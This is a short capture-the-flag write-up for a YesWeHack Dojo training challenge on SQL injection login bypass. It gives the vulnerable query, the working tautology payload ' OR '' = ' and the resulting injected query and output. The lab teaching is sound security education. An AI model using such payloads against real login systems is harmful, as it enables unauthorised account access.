# 💉 SQL Injection - Simple Login Bypass

**🧭 Challenge URL:** https://dojo-yeswehack.com/challenge/play/dd8a8733-3d52-47d5-a93b-6cb233c82d6b
**🧩 Category:** [Modules](https://dojo-yeswehack.com/learn/vulnerabilities/sqli)
**✍️ Author:** [YesWeHack](https://dojo-yeswehack.com/user/52828427-f066-4d31-af22-83b74ddd5867)

---

## 🧠 Skills

> **Required:** *Basic SQL syntax (`SELECT`, `WHERE`, logical operators)*

> **Learned:** *Basic SQL Injection (SQLi), Login bypass using boolean tautologies (`OR`), Injecting without parentheses or SQL comments*

---

## 💬 Information

> **The most Basic SQL injection ever**
> Try to find a way to login as the admin.
> Goal: `is_valid_password = 1`

**Code**
```sql
SELECT 
  (`password` = '') is_valid_password
FROM users 
WHERE username = 'admin' 
LIMIT 1;
```

---

## 📜 Write Up

First, we can see that we need to manipulate the `password` condition inside the `SELECT` statement.

However, the filter blocks the use of `()`, which prevents us from commenting out the rest of the condition.

Instead, we can add a condition using **OR** to compare `'' = ''`, which evaluates to **True** and makes our SQL injection succeed.

- **Input:** `' OR '' = '`
- **Result:** `[{"is_valid_password":1}]`

Our final SQL query looks like this:
```sql
SELECT 
  (`password` = '' OR '' = '') is_valid_password
FROM users 
WHERE username = 'admin' 
LIMIT 1;
```